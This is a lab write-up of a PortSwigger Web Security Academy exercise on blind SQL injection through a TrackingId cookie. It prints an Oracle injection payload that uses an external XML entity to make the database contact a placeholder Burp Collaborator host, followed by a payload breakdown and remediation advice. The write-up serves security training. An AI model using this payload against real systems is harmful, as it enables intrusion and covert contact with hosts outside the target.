# Blind SQL Injection with Out-of-Band Interaction    

## Vulnerability Overview

**Vulnerability Type:** Blind SQL Injection (OOB)  
**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Practitioner  
**Status:** Solved

### Description

The application uses a `TrackingId` cookie for analytics and incorporates its value into a SQL query.

The SQL query executes asynchronously and does not affect the application's HTTP response. Therefore, traditional response-based SQL injection techniques cannot directly reveal the query result.

However, the database can be induced to perform an out-of-band (OOB) interaction with an external domain.

The vulnerability was exploited by triggering a DNS lookup to Burp Collaborator.

## Source & Sink Identification

### Source

The user-controlled `TrackingId` cookie:

```http
Cookie: TrackingId=someRandomValue
```

The cookie value is the injection source because it is incorporated into the application's SQL query.

### Sink

The SQL query executed by the backend database.

The injected SQL expression reaches the database query execution context, where the Oracle XML processing functions can trigger an external DNS lookup.

## Vulnerable Code Analysis

The lab does not provide the application's backend source code. Therefore, the following represents the conceptual vulnerable query structure:

```sql
SELECT ...
FROM ...
WHERE tracking_id = '<USER_INPUT>';
```

The application inserts the cookie value into the SQL query without safely separating data from SQL syntax.

Because the query executes asynchronously, its result does not influence the visible HTTP response.

This makes the vulnerability blind and requires an alternative detection channel.

## Proof of Concept (PoC)

### Injection Point

```http
TrackingId=INJECT_HERE
```

### OOB Payload

The payload uses Oracle-specific XML processing functions and an external entity to trigger a DNS lookup.

```sql
' UNION SELECT EXTRACTVALUE(
    XMLTYPE(
        '<?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE root [
          <!ENTITY % remote SYSTEM
          "http://BURP-COLLABORATOR-SUBDOMAIN/">
          %remote;
        ]>'
    ),
    '/l'
) FROM dual--
```

Replace `BURP-COLLABORATOR-SUBDOMAIN` with the generated Burp Collaborator domain.

### Verification

After sending the modified request, the external interaction was checked in Burp Collaborator.

The DNS interaction confirmed that the injected database expression successfully triggered an out-of-band lookup.

The lab was solved.

## Payload Breakdown

| Component | Explanation |
|---|---|
| `'` | Closes the original SQL string |
| `UNION SELECT` | Adds an injected SQL query |
| `XMLTYPE()` | Parses the supplied XML document |
| `EXTRACTVALUE()` | Evaluates an XPath expression against the XML |
| `<!DOCTYPE>` | Defines the XML document type |
| `<!ENTITY % remote SYSTEM ...>` | Declares an external parameter entity |
| `%remote;` | References the external entity |
| Collaborator domain | Receives the DNS interaction |
| `FROM dual` | Uses Oracle's dummy table |
| `--` | Comments out the remaining SQL query |

## Attack Flow

1. Identified the `TrackingId` cookie as the SQL injection point.
2. Recognized that the SQL query executes asynchronously.
3. Determined that the HTTP response does not reveal the query result.
4. Used an Oracle-specific OOB SQL injection payload.
5. Incorporated an external entity referencing the Burp Collaborator domain.
6. Sent the modified request.
7. Observed the DNS interaction in Burp Collaborator.
8. Confirmed the vulnerability and solved the lab.

## Impact

Depending on the database configuration and network restrictions, an OOB SQL injection vulnerability may allow an attacker to:

- Confirm SQL injection when application responses provide no useful feedback.
- Trigger external DNS or HTTP interactions from the database server.
- Potentially extract database information through external interaction channels.
- Bypass limitations of response-based and time-based detection techniques.

The actual impact depends on the database privileges, available functions, and outbound network access.

## Remediation

- Use parameterized queries or prepared statements.
- Never concatenate untrusted cookie values directly into SQL queries.
- Apply appropriate input validation as an additional security layer.
- Restrict unnecessary outbound DNS and HTTP traffic from database servers.
- Disable or restrict dangerous XML external entity processing where possible.
- Apply least-privilege permissions to database accounts.

## Key Learning Points

- Blind SQL injection does not always require visible response differences.
- Asynchronous SQL execution can make response-based detection ineffective.
- Out-of-band interaction provides an alternative channel for detecting SQL injection.
- Oracle XML processing functions can be abused to trigger external entity resolution.
- Burp Collaborator can identify DNS and HTTP interactions originating from the target.
- A successful DNS callback is evidence of server-side interaction, but the actual impact must be assessed separately.
